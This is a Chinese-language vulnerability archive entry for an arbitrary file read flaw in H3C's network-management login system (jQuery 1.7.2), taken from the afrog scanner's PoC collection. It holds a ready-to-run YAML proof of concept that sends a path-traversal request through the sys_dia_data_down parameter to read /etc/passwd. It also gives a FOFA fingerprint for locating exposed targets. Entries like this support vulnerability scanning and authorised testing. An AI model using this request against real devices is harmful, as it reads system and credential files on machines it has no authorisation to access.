---
title: 'h3c-jquery-172-file-read: H3C 用户网管登录系统 jQuery-1.7.2 存在任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C用户网管登录系统jQuery-1.7.2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-jquery-172-file-read.yaml
biupoc_url: https://poc.biu.life/ti/hAV3Xnva3e4NtHtaOefrTaj0eoT44HElOdn3YhNZmGt6xnpyYKDWZkHNO2VLmTf5AHKLuiKUELPXG_suJEL3Zp026NM5zK5J2vHRIH8h-vanaCSZI7azJKBvUW9Jius-LHcCgn_i8zJ5LOucEwc92GG0csNF
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/1761140.html
- https://buaq.net/go-166524.html
- https://github.com/adysec/POC/blob/main/wpoc/H3C/H3C%E7%BD%91%E7%BB%9C%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2191584.html
- https://github.com/zan8in/pocwiki/blob/main/H3C%E7%BD%91%E7%BB%9C%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-poc/blob/main/H3C-Next-generation-firewall-File-read.json
---

# h3c-jquery-172-file-read: H3C 用户网管登录系统 jQuery-1.7.2 存在任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hAV3Xnva3e4NtHtaOefrTaj0eoT44HElOdn3YhNZmGt6xnpyYKDWZkHNO2VLmTf5AHKLuiKUELPXG_suJEL3Zp026NM5zK5J2vHRIH8h-vanaCSZI7azJKBvUW9Jius-LHcCgn_i8zJ5LOucEwc92GG0csNF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C用户网管登录系统jQuery-1.7.2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

h3c用户网管登录系统jQuery-1.7.2存在任意文件读取漏洞，其1.7.2版本的sys_dia_data_down模块存在任意文件读取漏洞，攻击者可通过前台读取任意文件。fofa: body="webui/js/jquerylib/jquery-1.7.2.min.js"

## PoC

```yaml
id: h3c-jquery-172-file-read

info:
  name: H3C 用户网管登录系统 jQuery-1.7.2 存在任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    h3c用户网管登录系统jQuery-1.7.2存在任意文件读取漏洞，其1.7.2版本的sys_dia_data_down模块存在任意文件读取漏洞，攻击者可通过前台读取任意文件。
    fofa: body="webui/js/jquerylib/jquery-1.7.2.min.js"
  reference:
    - https://mp.weixin.qq.com/s/PnFzkwH4NZ0FhkKQ73l1IQ
  created: 2023/05/26

rules:
  r0:
    request:
      method: GET
      path: /webui/?file_name=../../../../../etc/passwd&g=sys_dia_data_down
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_h3c-jquery-172-file-read-h3c-用户网管登录系统-jquery-1-7-2-存在任意文件读取.yaml`](../../pocs/2025/2025_h3c-jquery-172-file-read-h3c-用户网管登录系统-jquery-1-7-2-存在任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-jquery-172-file-read.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/1761140.html
- https://buaq.net/go-166524.html
- https://github.com/adysec/POC/blob/main/wpoc/H3C/H3C%E7%BD%91%E7%BB%9C%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2191584.html
- https://github.com/zan8in/pocwiki/blob/main/H3C%E7%BD%91%E7%BB%9C%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/emadshanab/goby-poc/blob/main/H3C-Next-generation-firewall-File-read.json
